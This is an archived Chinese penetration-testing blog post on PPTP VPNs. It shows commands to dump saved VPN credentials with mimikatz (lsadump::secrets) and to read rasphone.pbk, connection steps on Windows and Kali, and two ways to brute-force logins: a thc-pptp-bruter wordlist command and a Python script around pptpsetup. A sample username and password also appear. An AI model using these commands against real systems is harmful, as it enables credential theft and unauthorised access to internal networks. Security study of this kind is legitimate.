---
title: 渗透技巧——PPTP口令的获取与爆破
author: 3gstudent
blog_name: 3gstudent's Blog
blog_url: https://3gstudent.github.io/
source_url: https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-PPTP%E5%8F%A3%E4%BB%A4%E7%9A%84%E8%8E%B7%E5%8F%96%E4%B8%8E%E7%88%86%E7%A0%B4
published_at: '2018-09-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 0x00 前言
license: 版权归原作者所有
content_hash: sha256:c463e68b1d4df2286f0dcee101f88a50bad86f901b1e902a11d8f1734d307132
---

> **原文标题**：渗透技巧——PPTP口令的获取与爆破
> **作者 / 博客**：3gstudent（[3gstudent's Blog](https://3gstudent.github.io/)）
> **原文链接**：<https://3gstudent.github.io/%E6%B8%97%E9%80%8F%E6%8A%80%E5%B7%A7-PPTP%E5%8F%A3%E4%BB%A4%E7%9A%84%E8%8E%B7%E5%8F%96%E4%B8%8E%E7%88%86%E7%A0%B4>
> **发布日期**：2018-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 渗透技巧——PPTP口令的获取与爆破

23 Sep 2018

## 0x00 前言

---

PPTP(即点对点隧道协议)可以使远程用户通过拨入ISP访问企业内网。

在渗透测试中，如果获得了用户的PPTP口令，就能远程拨入内网，做进一步渗透。

本文将要介绍命令行下导出PPTP配置信息和口令的方法，开源PPTP口令爆破的脚本

## 0x01 简介

---

本文将要介绍以下内容：

- Windows系统命令行下PPTP配置信息和口令的获取
- Windows系统命令行开启和关闭VPN连接
- Windows系统连接PPTP的方法和细节
- Kali系统连接PPTP的方法和细节
- PPTP口令爆破的脚本细节

## 0x02 Windows系统命令行下PPTP配置信息和口令的获取

---

### 1、获取PPTP配置信息

Windows系统拨号和宽带连接的配置信息存储在固定位置，路径如下：

`%APPDATA%\Microsoft\Network\Connections\Pbk\rasphone.pbk`

查看该文件即可获得PPTP连接的配置信息，包括服务器IP，不包含连接用户名和口令

VPN连接的名称为`VPN Connection`，如下图

![Alt text](./images/01.png)

PhoneNumber表示连接的服务器IP，如下图

![Alt text](./images/02.webp)

### 2、获得内网IP

```
ipconfig
```

获得内网IP，如下图

![Alt text](./images/03.png)

### 3、获得PPTP口令

使用工具mimiaktz，命令如下：

```
mimikatz.exe privilege::debug token::elevate lsadump::secrets exit
```

获得连接用户名和口令，如下图

![Alt text](./images/04.png)

### 4、命令行下连接VPN

```
rasdial "VPN Connection" zhaodg oZ7iFk25
```

如下图

![Alt text](./images/05.png)

### 5、命令行关闭VPN连接

```
rasphone -h "VPN Connection"
```

## 0x03 Windows系统PPTP连接的方法和细节

---

1.

![Alt text](./images/06.webp)

2.

![Alt text](./images/07.webp)

3.

![Alt text](./images/08.webp)

4.选择创建新连接

5.填入服务器IP，选中稍后连接

![Alt text](./images/09.webp)

6.填入用户名口令

7.点击连接后，选择跳过

接下来修改VPN属性，`Security`->`Type of VPN`,选择`Point to Point Tunneling Protocol(PPTP)`

![Alt text](./images/10.webp)

**注：**

创建成功后，指定`Point to Point Tunneling Protocol(PPTP)`可缩短连接等待的时间

8.连接

## 0x04 Kali系统PPTP连接的方法和细节

---

### 方法1：通过界面

1.安装

```
apt-get install network-manager-pptp network-manager-pptp-gnome
```

2.

`Settings`->`Network`->`VPN`

![Alt text](./images/11.webp)

3.

`Identity`->`Advanced...`

去掉PAP,CHAP,EAP

选择`Use Point-to-Point encryption(MPPE)`

![Alt text](./images/12.webp)

**注：**

如果无法连接，修改文件`/etc/NetworkManager/NetworkManager.conf`

`managed=false`修改成`managed=true`

重启系统

### 方法2：通过pptpsetup

1.连接

```
pptpsetup --create vpn --server 5x.xxx.xxx.xx2 --username zhaodg --password oZ7iFk25 --encrypt --start
```

远程IP为192.168.0.1，如下图

![Alt text](./images/13.webp)

2.修改路由表

将默认路由表修改为远程IP

```
route del default
route add default gw 192.168.0.1
```

## 0x05 PPTP口令爆破

---

PPTP服务器默认开放1723端口

### 1、PPTP brute forcer

源代码：

https://github.com/BlackArch/thc-pptp-bruter

kali默认支持

通过字典爆破的命令如下：

```
cat wordlist | thc-pptp-bruter -u zhaodg <IP>
```

如下图

![Alt text](./images/14.webp)

**注：**

PPTP搭建于centos

### 2、编写python脚本实现

有些设备的PPTP无法使用PPTP brute forcer进行爆破

于是尝试使用python调用pptpsetup实现

通过os.popen执行命令，测试代码如下：

```
import os
def test_vpn(ip,name,password):
	command = 'pptpsetup --create testvpn --server '+ip+' --username '+name+' --password '+password+' --encrypt --start'
	print command
	vpn_status =  os.popen(command).read()
	print vpn_status

if __name__ == '__main__':
	test_vpn('5x.xxx.xxx.xx2','zhaodg','oZ7iFk25')
```

测试过程中出现bug：

如果登录成功，进程pptp不会退出，导致脚本阻塞，无法获得回显

只有结束进程pptp后，才能获得回显

所以这里需要使用子进程的方式实现：

子进程执行pptpsetup命令，父进程不等待

随之产生新的问题：

如何获得子进程的结果，判断是否登录成功

这里选择一个简单直接的方法：

等待10秒，然后执行ifconfig，如果登录成功，会产生新的网卡设备`ppp0`，否则，当前用户名口令错误

登录成功后，选择清理进程，执行命令：

```
pkill pptp
```

清除连接信息：

```
pptpsetup --delete testvpn
```

完整代码可参考：

https://github.com/3gstudent/Homework-of-Python/blob/master/pptp_password_hack.py

代码会读取文件wordlist，获得口令字典，对指定IP尝试连接，连接成功后记录口令，清除进程和连接

测试如下图

![Alt text](./images/15.webp)

## 0x06 小结

---

本文介绍了命令行下导出PPTP配置信息和口令的方法，通过命令行能够实现开启和关闭VPN连接。

实例演示了Windows和Kali系统连接PPTP的方法，最后开源了调用pptpsetup实现PPTP口令爆破的脚本，分析脚本实现细节。

---

[LEAVE A REPLY](https://github.com/3gstudent/feedback/issues/new)
